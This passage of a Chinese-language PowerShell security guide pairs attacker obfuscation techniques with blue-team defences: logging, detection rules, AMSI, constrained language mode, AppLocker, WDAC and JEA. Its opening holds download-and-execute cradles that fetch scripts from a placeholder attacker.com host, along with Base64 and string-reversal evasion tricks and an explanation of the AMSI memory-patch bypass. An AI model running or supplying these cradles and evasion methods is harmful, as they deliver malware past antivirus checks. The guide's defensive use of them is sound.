# 技术五: 反转字符串绕过 (对抗基于完整字符串匹配的规则)
$reversed_iex = 'xeI'  # "IeX" 的反转 (大小写混合)
$real_iex = $reversed_iex[-1..-3] -join ''  # 还原为 "Iex"
& $real_iex "Write-Host 'String reverse bypass'"

# 技术六: 利用 ForEach-Object 的 % 别名链式处理
# 从远程下载内容, 逐行处理并执行 (绕过整体字符串检测)
(New-Object Net.WebClient).DownloadString('http://attacker.com/payload.ps1') |
    % { Invoke-Expression $_ }  # 逐行执行脚本内容
```

---

### 3.9 综合混淆案例: 多层叠加的对抗性载荷

以下演示攻击者如何将多种技术叠加, 创建极难被检测的混淆载荷:

```powershell
# 层级 1: 基础载荷 (明文, 会被 AMSI 立即检测)
$base_payload = "IEX (New-Object Net.WebClient).DownloadString('http://attacker.com/stage2.ps1')"

# 层级 2: Base64 编码 (绕过简单关键词检测)
$encoded1 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($base_payload))

# 层级 3: 反转 Base64 字符串 (增加静态分析难度)
$reversed = ($encoded1.ToCharArray() | ForEach-Object { $_ }) -join ''
# 实际上在此处可以做字符反转: $reversed = -join $encoded1[-1..-($encoded1.Length)]

# 层级 4: 将最终解码逻辑嵌入新的 Base64 载荷
# 解码脚本: 将反转的字符串还原并执行
$decoder = "powershell -enc $encoded1"

# 最终: 攻击者在目标机器上仅需执行一条外观无害的命令
# 蓝队看到的只是一串 Base64 字符串, 需要多次解码才能还原真实意图
```

---

## 四. 蓝队御敌: 从底层审计到终极纵深防御体系

### 4.1 全面审计与事件日志 — EDR 与监控的基石

单纯依靠执行策略防御是失败的策略. 企业必须建立全面的可见性基础设施. PowerShell 5.0+ 提供了三大关键日志功能.

#### 4.1.1 脚本块日志 (Script Block Logging) — 揭穿混淆的利器

脚本块日志记录 PowerShell 引擎**在执行前对脚本块进行解码和反混淆之后**的真实内容. 这意味着, 即使攻击者使用了十层 Base64 编码或字符替换, **日志中记录的永远是最终的明文代码**. 这是蓝队对抗混淆的最重要武器.

```powershell
# 方法一: 通过 GPO 开启 (推荐, 可批量下发到所有机器)
# GPO 路径: 
# Computer Configuration > Administrative Templates >
# Windows Components > Windows PowerShell >
# Turn on PowerShell Script Block Logging

# 方法二: 通过注册表手动开启 (单机配置/测试用)
$sbLogPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging"

# 创建注册表路径 (如果不存在)
if (-not (Test-Path $sbLogPath)) {
    New-Item -Path $sbLogPath -Force | Out-Null
}

# 开启脚本块日志记录
Set-ItemProperty -Path $sbLogPath -Name "EnableScriptBlockLogging" -Value 1 -Type DWord

# 开启可疑脚本块详细日志 (记录所有脚本块, 包括非可疑的, 数据量大但全面)
Set-ItemProperty -Path $sbLogPath -Name "EnableScriptBlockInvocationLogging" -Value 1 -Type DWord

Write-Host "脚本块日志已开启. 日志将记录到 Windows PowerShell 事件通道."
```

**日志记录位置**: `Microsoft-Windows-PowerShell/Operational` 事件通道

```powershell
# 查询最近的脚本块日志 (Event ID 4104)
Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational" |
    Where-Object { $_.Id -eq 4104 } |
    Select-Object -First 20 |
    Format-List TimeCreated, Message
```

#### 4.1.2 模块日志 (Module Logging)

模块日志记录 PowerShell 模块的每一次函数调用及其参数. 粒度比脚本块日志低, 但对跟踪具体命令调用非常有价值.

```powershell
# 通过注册表开启模块日志
$modulePath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging"

if (-not (Test-Path $modulePath)) {
    New-Item -Path $modulePath -Force | Out-Null
}

# 开启模块日志
Set-ItemProperty -Path $modulePath -Name "EnableModuleLogging" -Value 1 -Type DWord

# 配置要记录哪些模块 (使用 * 通配符记录所有模块)
$moduleNames = "$modulePath\ModuleNames"
if (-not (Test-Path $moduleNames)) {
    New-Item -Path $moduleNames -Force | Out-Null
}

# 记录所有模块 (生产环境建议先测试数据量)
Set-ItemProperty -Path $moduleNames -Name "*" -Value "*" -Type String

Write-Host "模块日志已开启. 将记录所有 PowerShell 模块的调用情况."
```

#### 4.1.3 转录日志 (Transcription Logging)

转录日志将 PowerShell 会话的完整输入输出记录到文本文件中, 类似于会话录像. 对于事后取证极为有价值.

```powershell
# 通过注册表开启转录日志
$transcriptPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription"

if (-not (Test-Path $transcriptPath)) {
    New-Item -Path $transcriptPath -Force | Out-Null
}

# 开启转录
Set-ItemProperty -Path $transcriptPath -Name "EnableTranscripting" -Value 1 -Type DWord

# 设置转录文件保存目录 (建议保存到网络共享, 防止攻击者删除本地日志)
# 确保该目录权限为只写 (攻击者无法读取其他人的日志)
$logDir = "\\fileserver\PowerShellLogs$"
Set-ItemProperty -Path $transcriptPath -Name "OutputDirectory" -Value $logDir -Type String

# 在转录文件中包含调用时间戳 (有助于关联其他日志)
Set-ItemProperty -Path $transcriptPath -Name "EnableInvocationHeader" -Value 1 -Type DWord

Write-Host "转录日志已开启. 所有 PowerShell 会话将被记录到: $logDir"
```

#### 4.1.4 关键事件 ID 深度解析

| Event ID | 事件通道 | 描述 | 安全意义 |
|---|---|---|---|
| **4104** | PS/Operational | 脚本块内容记录 | **最重要**: 记录反混淆后的真实代码, 包括动态生成的脚本块 |
| **4103** | PS/Operational | 模块函数调用记录 | 追踪具体命令调用和参数 |
| **400** | Windows PowerShell | 引擎状态: 已启动 | 追踪 PS 实例的生命周期, 识别异常启动 |
| **403** | Windows PowerShell | 引擎状态: 已停止 | 配合 400 计算会话时长 |
| **600** | Windows PowerShell | Provider 已启动 | 追踪文件系统, 注册表等 Provider 的访问 |
| **4688** | Security | 进程创建 (需开启审计) | 记录 powershell.exe 启动命令行参数 |

```powershell
# 蓝队: 实时监控关键 Event ID 4104 中的高危关键词
# 此脚本可用于快速检索历史日志中的可疑脚本块

function Search-SuspiciousScriptBlocks {
    param (
        [int]$MaxEvents = 1000,    # 检索的最大事件数量
        [string[]]$Keywords = @(   # 高危关键词列表
            'DownloadString',
            'IEX',
            'Invoke-Expression',
            'EncodedCommand',
            'WebClient',
            'DownloadFile',
            'Bypass',
            'AMSI',
            'AmsiScanBuffer',
            'VirtualAlloc',
            'WriteProcessMemory',
            'mimikatz',
            'sekurlsa',
            'powersploit'
        )
    )

    Write-Host "正在检索最近 $MaxEvents 条 PowerShell 脚本块日志 (Event ID 4104)..." -ForegroundColor Cyan

    $events = Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational" -MaxEvents $MaxEvents |
        Where-Object { $_.Id -eq 4104 }

    $suspiciousEvents = @()

    foreach ($event in $events) {
        $message = $event.Message
        foreach ($keyword in $Keywords) {
            if ($message -match [regex]::Escape($keyword)) {
                $suspiciousEvents += [PSCustomObject]@{
                    TimeCreated = $event.TimeCreated
                    EventID     = $event.Id
                    MachineName = $event.MachineName
                    Keyword     = $keyword
                    # 截取日志中的关键片段 (避免输出过多)
                    Preview     = ($message -split "`n" |
                                    Where-Object { $_ -match [regex]::Escape($keyword) } |
                                    Select-Object -First 3) -join " | "
                }
                break  # 同一个事件只记录一次
            }
        }
    }

    if ($suspiciousEvents.Count -gt 0) {
        Write-Host "发现 $($suspiciousEvents.Count) 条可疑脚本块日志:" -ForegroundColor Red
        $suspiciousEvents | Sort-Object TimeCreated -Descending | Format-Table -AutoSize
    } else {
        Write-Host "未发现包含高危关键词的脚本块日志." -ForegroundColor Green
    }

    return $suspiciousEvents
}

# 执行检索
$results = Search-SuspiciousScriptBlocks -MaxEvents 5000
```

#### 4.1.5 SIEM/ELK 告警规则参考

以下是可用于 SIEM 平台 (如 Elastic SIEM, Splunk, Microsoft Sentinel) 的检测逻辑:

```json
{
  "rule_name": "PowerShell_ExecutionPolicy_Bypass_Detected",
  "description": "检测通过命令行参数绕过 PowerShell 执行策略的行为",
  "severity": "HIGH",
  "detection_logic": {
    "process_name": "powershell.exe",
    "command_line_contains_any": [
      "-ExecutionPolicy Bypass",
      "-ExecutionPolicy bypass",
      "-ep bypass",
      "-EP bypass",
      "-ex bypass",
      "-execu",
      "Bypass"
    ],
    "AND_command_line_contains_any": [
      "-encoded",
      "-enc ",
      "DownloadString",
      "IEX",
      "Invoke-Expression",
      "-noprofile",
      "-windowstyle hidden",
      "-w hidden"
    ]
  },
  "response_action": "Alert + Quarantine + IR Team Notification"
}
```

```json
{
  "rule_name": "PowerShell_V2_Downgrade_Detected",
  "description": "检测攻击者降级到 PowerShell V2 以绕过 AMSI 和日志记录",
  "severity": "CRITICAL",
  "detection_logic": {
    "process_name": "powershell.exe",
    "command_line_contains": "-version 2"
  },
  "notes": "合法业务几乎不需要显式指定 PS V2, 触发即高可疑"
}
```

---

### 4.2 AMSI — 反恶意软件扫描接口的降维打击与对抗

#### 4.2.1 AMSI 的工作原理: "最后一刻的检票员"

AMSI (Antimalware Scan Interface) 是微软在 Windows 10 和 Windows Server 2016 中引入的一个关键安全框架. 理解它的工作原理, 需要明白它解决的核心问题: **如何检测混淆和加密的恶意代码?**

传统的静态文件扫描面临一个根本困境: 恶意代码被多层加密混淆后, 静态哈希和特征码完全失效. 而 AMSI 的天才之处在于: **它不在文件层面扫描, 而是在代码即将被执行的最后一毫秒进行扫描**.

```
[混淆的恶意脚本]
        |
        v  (Base64解码, 字符串反转, 变量替换...)
[PowerShell 引擎完成所有解混淆工作]
        |
        v  (在代码进入 JIT 编译/执行之前)
[AMSI: 将解混淆后的明文代码发送给杀毒引擎]
        |
        v  (Windows Defender / 第三方 AV 进行特征扫描)
[扫描结果: 干净 / 恶意]
        |
     /     \
  执行     阻止并报警
```

**AMSI 集成点** (PowerShell 以外同样有 AMSI 钩子):
- PowerShell 5.0+ 脚本执行
- VBScript / JScript 执行
- WMI 查询
- Office 宏 (通过 AMSI 扫描)
- .NET 程序集加载

```powershell
# 蓝队工具: 验证 AMSI 是否正常工作
# 微软官方提供了一个无害的测试字符串 (类似 EICAR 测试文件)
# 注意: 直接在命令行输入此字符串会触发 AMSI, 以下是安全的验证方式

function Test-AmsiStatus {
    $testScript = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-AMSI-TEST-FILE!$H+H*'
    # 注意: 实际测试请在隔离环境中进行
    # AMSI 应检测此字符串并阻止执行
    Write-Host "AMSI 状态: 如果此命令被 Windows Defender 阻止, 则 AMSI 正常工作" -ForegroundColor Yellow
    Write-Host "当前系统 AMSI 实现:" -ForegroundColor Cyan

    # 通过 WMI 检查 Windows Defender 状态
    $defender = Get-MpComputerStatus -ErrorAction SilentlyContinue
    if ($defender) {
        [PSCustomObject]@{
            RealTimeProtection = $defender.RealTimeProtectionEnabled
            AMSIEnabled        = $true  # 如果 Defender 实时保护开启, AMSI 即生效
            AntivirusEnabled   = $defender.AntivirusEnabled
            BehaviorMonitor    = $defender.BehaviorMonitorEnabled
        }
    } else {
        Write-Warning "无法获取 Windows Defender 状态. 请确认 Defender 服务正在运行."
    }
}

Test-AmsiStatus
```

#### 4.2.2 红队的 AMSI Bypass 原理及蓝队防御

**AMSI Bypass 的核心原理是内存补丁 (Memory Patching)**. 攻击者利用 .NET 反射机制, 在进程内存中找到 `amsi.dll` 中的 `AmsiScanBuffer` 函数起始地址, 将其**开头几个字节**替换为 `ret` (返回 0 = 无威胁) 指令. 此后, 所有 AMSI 扫描请求都会被这个被篡改的函数立即返回"干净", 无论代码内容如何.

```
正常的 AmsiScanBuffer 函数:
+---------------------------------------+
| push rbp                              |
| mov rbp, rsp                          |
| ... (正常的扫描逻辑)                  |
| call AmsiProvider -> Defender 扫描    |
| return result                         |
+---------------------------------------+

被 Patch 后的 AmsiScanBuffer:
+---------------------------------------+
| xor eax, eax  (将返回值设为 0)        |
| ret            (立即返回 = 无威胁)    |
| ... (以下代码永远不会执行)            |
+---------------------------------------+
```

> **重要说明**: 以下展示 AMSI Bypass 的概念性逻辑仅用于防御研究人员理解攻击原理. 实际的 AMSI Bypass 代码已被 Windows Defender 检测并阻止.

```powershell
# 防御方: 监控 AMSI 是否被篡改 (蓝队检测脚本)
function Test-AmsiIntegrity {
    try {
        # 加载 amsi.dll 并检查 AmsiScanBuffer 函数的完整性
        $amsiDll = [System.Runtime.InteropServices.Marshal]::GetHINSTANCE(
            [System.Reflection.Assembly]::LoadWithPartialName('Microsoft.CSharp').ManifestModule
        )
        # 实际的完整性检测需要通过 EDR 产品实现, 此处仅展示思路

        # 通过检查 amsi.dll 是否被从另一个路径加载 (可能被替换)
        $amsiPath = (Get-Process -Id $PID).Modules |
            Where-Object { $_.ModuleName -eq 'amsi.dll' } |
            Select-Object -ExpandProperty FileName

        if ($amsiPath -eq "$env:SystemRoot\System32\amsi.dll") {
            Write-Host "AMSI DLL 路径正常: $amsiPath" -ForegroundColor Green
        } else {
            Write-Warning "AMSI DLL 路径异常! 可能已被替换: $amsiPath"
        }
    } catch {
        Write-Warning "无法验证 AMSI 完整性: $_"
    }
}

Test-AmsiIntegrity
```

**蓝队防御 AMSI Bypass 的核心策略:**

1. **启用 Kernel Guard / HVCI (Hypervisor-Protected Code Integrity)**: 在 Virtualization-Based Security (VBS) 开启的情况下, 内存中的代码页受到虚拟机管理程序保护, 无法被用户模式的进程篡改, 从根本上阻止内存补丁攻击.

2. **部署 EDR 解决方案**: 现代 EDR 产品 (如 Microsoft Defender for Endpoint, CrowdStrike Falcon) 通过内核驱动在更底层监控内存操作, 能够检测 AMSI Bypass 尝试.

3. **开启 Windows Defender 防篡改保护**: 防止对 Defender 组件和设置的未经授权修改.

```powershell
# 开启 Windows Defender 防篡改保护 (需要 Windows 10 1903+)
Set-MpPreference -DisableTamperProtection $false

# 验证防篡改保护状态
(Get-MpComputerStatus).TamperProtectionSource
```

---

### 4.3 CLM — 约束语言模式的铁笼策略

#### 4.3.1 CLM 的工作机制

PowerShell 具有四种语言模式, 其中最重要的两种是:

| 语言模式 | 值 | 描述 |
|---|---|---|
| **FullLanguage** | FullLanguage | 完整功能, 默认模式 |
| **ConstrainedLanguage** | ConstrainedLanguage | 严格限制, 重要安全边界 |
| RestrictedLanguage | RestrictedLanguage | 极度受限, 仅用于数据文件 |
| NoLanguage | NoLanguage | 只能调用 .NET API |

**CLM (约束语言模式) 的核心限制:**

```powershell
# 检查当前语言模式
$ExecutionContext.SessionState.LanguageMode
# 输出: FullLanguage (默认) 或 ConstrainedLanguage (CLM 已激活)

# CLM 在以下几个维度对攻击工具形成"铁笼":

# 限制 1: 禁止调用任意 .NET 类型 (废掉 90% 的 PowerShell 攻击工具)
# 在 CLM 中, 以下代码会失败:
# $wc = New-Object System.Net.WebClient  # ERROR: 不允许创建 WebClient
# [System.Net.WebClient]::new()           # ERROR: 类型加速器受限

# 限制 2: 禁止 Add-Type (无法动态编译和加载 C# 代码)
# Add-Type -TypeDefinition "..." # ERROR: CLM 下禁止

# 限制 3: 禁止 COM 对象的直接调用
# $shell = New-Object -ComObject Shell.Application  # ERROR: COM 对象受限

# 限制 4: 禁止访问 .NET 反射 (Reflection) API
# [Reflection.Assembly]::Load(...)  # ERROR

# 限制 5: 禁止直接调用 Windows API (P/Invoke)
# [System.Runtime.InteropServices.Marshal]::...  # ERROR

# 限制 6: 仅允许白名单内的 cmdlet, 无法自定义函数访问底层 .NET

# 允许的操作 (CLM 下仍可使用):
# - 基本算术, 字符串操作, 条件判断, 循环
# - 调用白名单内的 cmdlet (如 Get-ChildItem, Copy-Item 等)
# - 访问简单的变量
```

#### 4.3.2 CLM 的触发机制

CLM 并不是手动开启的 — 它是**由其他策略自动触发**的:

```powershell
# 触发场景 1: AppLocker 策略开启且脚本未通过签名
# 当 AppLocker 的 Script Rules 生效时, 未签名脚本将在 CLM 下执行

# 触发场景 2: WDAC (Windows Defender Application Control) 策略强制
# 这是最强的触发方式 (见 4.4 节详解)

# 触发场景 3: JEA (Just Enough Administration) 会话
# JEA 端点天然运行在 CLM 下

# 手动测试 CLM 效果 (在受控环境中)
function Test-CLMRestrictions {
    Write-Host "当前语言模式: $($ExecutionContext.SessionState.LanguageMode)" -ForegroundColor Cyan

    # 测试 1: 尝试创建 .NET 对象
    try {
        $null = [System.Net.WebClient]::new()
        Write-Host "测试 1 (.NET 对象创建): 成功 - 当前不在 CLM 保护下" -ForegroundColor Yellow
    } catch {
        Write-Host "测试 1 (.NET 对象创建): 被阻止 - CLM 正常工作!" -ForegroundColor Green
    }

    # 测试 2: 尝试调用 Reflection
    try {
        $null = [System.Reflection.Assembly]::GetExecutingAssembly()
        Write-Host "测试 2 (Reflection): 成功 - CLM 未生效" -ForegroundColor Yellow
    } catch {
        Write-Host "测试 2 (Reflection): 被阻止 - CLM 正常工作!" -ForegroundColor Green
    }

    # 测试 3: 尝试 Add-Type
    try {
        Add-Type -TypeDefinition "public class T { public static int X = 1; }" -ErrorAction Stop
        Write-Host "测试 3 (Add-Type): 成功 - CLM 未生效" -ForegroundColor Yellow
    } catch {
        Write-Host "测试 3 (Add-Type): 被阻止 - CLM 正常工作!" -ForegroundColor Green
    }
}

Test-CLMRestrictions
```

---

### 4.4 终极防线: WDAC 与 AppLocker 强制结合

#### 4.4.1 AppLocker 配置指南

AppLocker 通过规则集控制哪些脚本, 可执行文件和安装包可以运行. 当 AppLocker 的 Script 规则处于 Enforce 模式时, PowerShell 会自动切换到 CLM.

```powershell
# 查看当前 AppLocker 策略状态
Get-AppLockerPolicy -Effective | Format-List

# 查看特定规则集合
Get-AppLockerPolicy -Effective | Select-Object -ExpandProperty RuleCollections

# 创建基础 AppLocker 策略 (允许 Windows 目录和 Program Files 下的脚本)
# 注意: 在 GPO 中配置 AppLocker 是生产环境的推荐方式

$appLockerPolicy = @"
<AppLockerPolicy Version="1">
  <RuleCollection Type="Script" EnforcementMode="Enabled">
    <!-- 允许 Windows 系统目录下的脚本 -->
    <FilePathRule Id="a0a1a2a3-b0b1-c0c1-d0d1-e0e1e2e3e4e5"
                  Name="允许 Windows 目录脚本"
                  Description="允许 %WINDIR% 下的所有脚本"
                  UserOrGroupSid="S-1-1-0"
                  Action="Allow">
      <Conditions>
        <FilePathCondition Path="%WINDIR%\*" />
      </Conditions>
    </FilePathRule>
    <!-- 允许 Program Files 下的脚本 -->
    <FilePathRule Id="b1b2b3b4-c1c2-d1d2-e1e2-f1f2f3f4f5f6"
                  Name="允许 Program Files 目录脚本"
                  Description="允许 %PROGRAMFILES% 下的所有脚本"
                  UserOrGroupSid="S-1-1-0"
                  Action="Allow">
      <Conditions>
        <FilePathCondition Path="%PROGRAMFILES%\*" />
      </Conditions>
    </FilePathRule>
  </RuleCollection>
</AppLockerPolicy>
"@

# 应用策略 (需要管理员权限)
# Set-AppLockerPolicy -XmlPolicy $appLockerPolicy

# 测试脚本是否会被 AppLocker 允许或阻止
Test-AppLockerPolicy -Path "C:\Users\user\Desktop\test.ps1" -User Everyone
```

#### 4.4.2 WDAC — 最强的代码完整性策略

WDAC (Windows Defender Application Control, 前身为 Device Guard 代码完整性策略) 工作在**内核层面**, 通过 Hypervisor-Protected Code Integrity (HVCI) 提供远比 AppLocker 更强的保护. 这才是真正无懈可击的安全边界.

> **核心安全逻辑**: 当系统开启 WDAC/AppLocker 且脚本未通过签名认证时, PowerShell **自动且强制**降级到 CLM 运行. 没有例外, 没有绕过参数.

```powershell
# 步骤 1: 创建 WDAC 基础策略 (从默认模板开始)
# 注意: WDAC 策略通常从审计模式开始, 逐步过渡到强制模式

# 创建基于 Windows 默认策略的新策略
$policyId = "{A244370E-44C9-4C06-B551-F6016E563076}"  # 示例 GUID, 实际生成时使用 New-Guid
$policyPath = "C:\WDAC\BasePolicy.xml"

New-CIPolicy -Level Publisher -FilePath $policyPath `
    -UserPEs `
    -Fallback Hash

# 步骤 2: 合并与自定义策略 (添加受信任的发布者)
# Merge-CIPolicy -PolicyPaths @($policyPath, "C:\WDAC\Supplemental.xml") `
#     -OutputFilePath "C:\WDAC\MergedPolicy.xml"

# 步骤 3: 将 XML 策略转换为二进制格式 (系统只能读取二进制格式)
$binaryPolicyPath = "C:\Windows\System32\CodeIntegrity\SIPolicy.p7b"
# ConvertFrom-CIPolicy -XmlFilePath $policyPath -BinaryFilePath $binaryPolicyPath

# 步骤 4: 验证当前系统的代码完整性状态
$codeIntegrityStatus = Get-CimInstance -ClassName Win32_DeviceGuard `
    -Namespace root\Microsoft\Windows\DeviceGuard

[PSCustomObject]@{
    VirtualizationBasedSecurity   = $codeIntegrityStatus.VirtualizationBasedSecurityStatus
    CodeIntegrityPolicyEnforcement = $codeIntegrityStatus.CodeIntegrityPolicyEnforcementStatus
    HypervisorEnforcedCI          = $codeIntegrityStatus.HypervisorEnforcedCodeIntegrityStatus
}
```

#### 4.4.3 WDAC vs AppLocker 深度对比

| 特性 | AppLocker | WDAC |
|---|---|---|
| **作用层次** | 用户模式 (User Mode) | 内核模式 + 虚拟机管理程序 |
| **管理员可绕过?** | **可以** (管理员可禁用服务) | **不可以** (受 HVCI 保护) |
| **CLM 触发** | 是 | 是 (更强制) |
| **保护范围** | 脚本, EXE, DLL (按规则) | 所有代码页写入保护 |
| **最低系统要求** | Windows 7 Enterprise | Windows 10 Enterprise + VT-x/AMD-V |
| **管理复杂度** | 中等 | 较高 |
| **推荐场景** | 中型企业基础防护 | 高安全级别环境 (金融, 军事, 政府) |

```powershell
# 蓝队验证: 确认 PowerShell 在 WDAC 策略下自动降级到 CLM
function Verify-WDACCLMEnforcement {
    $languageMode = $ExecutionContext.SessionState.LanguageMode
    $wdacStatus = (Get-CimInstance -ClassName Win32_DeviceGuard `
        -Namespace root\Microsoft\Windows\DeviceGuard `
        -ErrorAction SilentlyContinue).CodeIntegrityPolicyEnforcementStatus

    Write-Host "=== WDAC 与 CLM 状态检查 ===" -ForegroundColor Cyan
    Write-Host "PowerShell 语言模式: $languageMode" -ForegroundColor $(
        if ($languageMode -eq 'ConstrainedLanguage') { 'Green' } else { 'Red' }
    )
    Write-Host "WDAC 代码完整性策略状态: $wdacStatus"

    if ($languageMode -eq 'ConstrainedLanguage') {
        Write-Host "结论: WDAC/AppLocker 策略生效, PowerShell 已自动降级到约束语言模式." `
            -ForegroundColor Green
    } else {
        Write-Host "警告: PowerShell 处于完全语言模式, CLM 未激活!" -ForegroundColor Red
        Write-Host "建议: 检查 WDAC/AppLocker 策略配置." -ForegroundColor Yellow
    }
}

Verify-WDACCLMEnforcement
```

---

### 4.5 最小权限管理: JEA (充分必要管理)

#### 4.5.1 JEA 的核心理念

JEA (Just Enough Administration) 解决了企业安全中一个长期存在的悖论: **管理员需要特权才能完成工作, 但特权账户一旦被攻陷, 就是灾难性的**.

JEA 的设计理念是: **即便是管理员, 也只能执行完成当前工作角色所必需的最小命令集合**. 通过 JEA, 运维人员可以在无需完整管理员权限的情况下, 完成特定的管理任务.

```
传统模型:
[域管理员账户] ---> [无限权限] ---> [一旦被攻陷 = 整个域沦陷]

JEA 模型:
[普通账户] ---> [JEA 端点] ---> [虚拟管理员账户] ---> [仅允许白名单命令]
    (低权限)   (代理提权)    (在后台以高权限运行)  (攻击者无法滥用)
```

#### 4.5.2 JEA 配置实战

JEA 由两种配置文件构成: 角色功能文件 (`.psrc`) 和会话配置文件 (`.pssc`).

```powershell
# 步骤 1: 创建角色功能文件 (.psrc)
# 定义特定角色可以使用的命令白名单

$psrcPath = "C:\JEA\RoleCapabilities\WebAdmins.psrc"
New-Item -Path (Split-Path $psrcPath) -ItemType Directory -Force | Out-Null

New-PSRoleCapabilityFile -Path $psrcPath `
    -Author "Security Team" `
    -Description "Web 服务器管理员角色 - 仅允许 IIS 和应用程序池相关操作" `
    -VisibleCmdlets @(
        # 明确列出允许使用的 cmdlet (白名单机制)
        'Get-WebSite',
        'Get-WebApplication',
        'Start-WebSite',
        'Stop-WebSite',
        'Restart-WebItem',
        @{
            Name       = 'Set-WebConfigurationProperty'
            # 对参数也实施白名单限制
            Parameters = @{
                Name          = 'Filter'
                ValidateSet   = @('system.applicationHost/sites/siteDefaults',
                                  'system.webServer/defaultDocument')
            }
        }
    ) `
    -VisibleExternalCommands @(
        # 允许特定的外部命令 (必须使用完整路径, 防止路径劫持)
        'C:\Windows\System32\iisreset.exe'
    ) `
    -VisibleProviders @(
        # 允许访问的 PSDrive Provider
        'FileSystem',
        'IIS'
    )

Write-Host "角色功能文件已创建: $psrcPath" -ForegroundColor Green

# 查看创建的角色功能文件内容
Get-Content $psrcPath
```

```powershell
# 步骤 2: 创建会话配置文件 (.pssc)
# 定义 JEA 端点的整体行为和权限映射

$psscPath = "C:\JEA\SessionConfigs\WebAdminSession.pssc"

New-PSSessionConfigurationFile -Path $psscPath `
    -SessionType RestrictedRemoteServer `    # 强制 CLM 模式
    -RunAsVirtualAccount `                   # 使用虚拟管理员账户 (最安全)
    -TranscriptDirectory "\\fileserver\JEALogs$" `  # 转录所有操作
    -RoleDefinitions @{
        # 将 AD 安全组映射到角色功能
        'CONTOSO\Web Admins' = @{
            RoleCapabilities = 'WebAdmins'   # 引用上面创建的 .psrc 文件名
        }
        'CONTOSO\Jr Web Admins' = @{
            RoleCapabilities = 'WebAdmins'
            # 可以进一步限制初级管理员的权限
        }
    } `
    -LanguageMode 'ConstrainedLanguage' `   # 强制约束语言模式
    -Author "Security Team" `
    -Description "Web 服务器管理的 JEA 端点 - 最小权限原则"

Write-Host "会话配置文件已创建: $psscPath" -ForegroundColor Green

# 步骤 3: 注册 JEA 端点 (将配置应用到系统)
Register-PSSessionConfiguration `
    -Name "WebAdminJEA" `
    -Path $psscPath `
    -Force

Write-Host "JEA 端点 'WebAdminJEA' 已注册." -ForegroundColor Green

# 步骤 4: 连接到 JEA 端点 (运维人员日常操作)
Enter-PSSession -ComputerName WebServer01 -ConfigurationName "WebAdminJEA"
# 此时运维人员处于 CLM 保护下的 JEA 会话中
# 只能使用 WebAdmins.psrc 中定义的命令
```

```powershell
# 步骤 5: JEA 审计与合规验证

# 查看所有已注册的 JEA 端点
Get-PSSessionConfiguration | Where-Object { $_.Name -ne 'microsoft.*' } |
    Select-Object Name, RunAsUser, Permission

# 测试特定用户在 JEA 端点中的有效权限
function Test-JEACapabilities {
    param(
        [string]$EndpointName = "WebAdminJEA",
        [string]$ComputerName = "localhost"
    )

    Write-Host "正在连接到 JEA 端点: $EndpointName" -ForegroundColor Cyan

    $session = New-PSSession -ComputerName $ComputerName `
        -ConfigurationName $EndpointName -ErrorAction Stop

    # 检查有效语言模式
    $langMode = Invoke-Command -Session $session -ScriptBlock {
        $ExecutionContext.SessionState.LanguageMode
    }
    Write-Host "JEA 会话语言模式: $langMode" -ForegroundColor $(
        if ($langMode -eq 'ConstrainedLanguage') { 'Green' } else { 'Red' }
    )

    # 列出可用命令
    $availableCommands = Invoke-Command -Session $session -ScriptBlock {
        Get-Command | Select-Object Name, CommandType
    }
    Write-Host "可用命令列表 ($($availableCommands.Count) 条):"
    $availableCommands | Format-Table -AutoSize

    Remove-PSSession -Session $session
}

Test-JEACapabilities
```

---

## 附录 A: 企业 PowerShell 安全加固检查清单

```powershell
# 一键安全状态检查脚本 (蓝队快速评估工具)
function Get-PSSecurityAuditReport {
    $report = [ordered]@{}

    # 1. 执行策略检查
    Write-Host "正在检查执行策略..." -ForegroundColor Cyan
    $policies = Get-ExecutionPolicy -List
    $report['ExecutionPolicies'] = $policies

    # 2. PowerShell 版本检查
    $report['PSVersion'] = $PSVersionTable.PSVersion
    $psv2 = Get-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2Root `
        -ErrorAction SilentlyContinue
    $report['PSV2Enabled'] = ($psv2.State -eq 'Enabled')

    # 3. 脚本块日志检查
    $sbLogKey = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging"
    $report['ScriptBlockLoggingEnabled'] = (
        (Get-ItemProperty -Path $sbLogKey -ErrorAction SilentlyContinue).EnableScriptBlockLogging -eq 1
    )

    # 4. 模块日志检查
    $mlKey = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging"
    $report['ModuleLoggingEnabled'] = (
        (Get-ItemProperty -Path $mlKey -ErrorAction SilentlyContinue).EnableModuleLogging -eq 1
    )

    # 5. 转录日志检查
    $tlKey = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription"
    $report['TranscriptionEnabled'] = (
        (Get-ItemProperty -Path $tlKey -ErrorAction SilentlyContinue).EnableTranscripting -eq 1
    )

    # 6. CLM 状态检查
    $report['LanguageMode'] = $ExecutionContext.SessionState.LanguageMode

    # 7. Windows Defender 状态
    $defender = Get-MpComputerStatus -ErrorAction SilentlyContinue
    $report['DefenderEnabled'] = $defender.AntivirusEnabled
    $report['RealTimeProtection'] = $defender.RealTimeProtectionEnabled
    $report['TamperProtection'] = $defender.TamperProtectionSource

    # 8. AppLocker 状态
    $appLocker = Get-AppLockerPolicy -Effective -ErrorAction SilentlyContinue
    $report['AppLockerEnabled'] = ($null -ne $appLocker)

    # 9. WDAC / DeviceGuard 状态
    $deviceGuard = Get-CimInstance -ClassName Win32_DeviceGuard `
        -Namespace root\Microsoft\Windows\DeviceGuard -ErrorAction SilentlyContinue
    $report['WDACEnabled'] = ($deviceGuard.CodeIntegrityPolicyEnforcementStatus -eq 2)

    # 10. 32 位 PowerShell 策略检查
    $wow64Path = "HKLM:\SOFTWARE\Wow6432Node\Microsoft\PowerShell\1\ShellIds\Microsoft.PowerShell"
    $report['32bitPSPolicy'] = (
        Get-ItemProperty -Path $wow64Path -ErrorAction SilentlyContinue
    ).ExecutionPolicy

    # 输出报告
    Write-Host "`n========== PowerShell 安全审计报告 ==========" -ForegroundColor Yellow
    foreach ($key in $report.Keys) {
        $value = $report[$key]
        $color = 'White'

        # 根据安全最佳实践着色
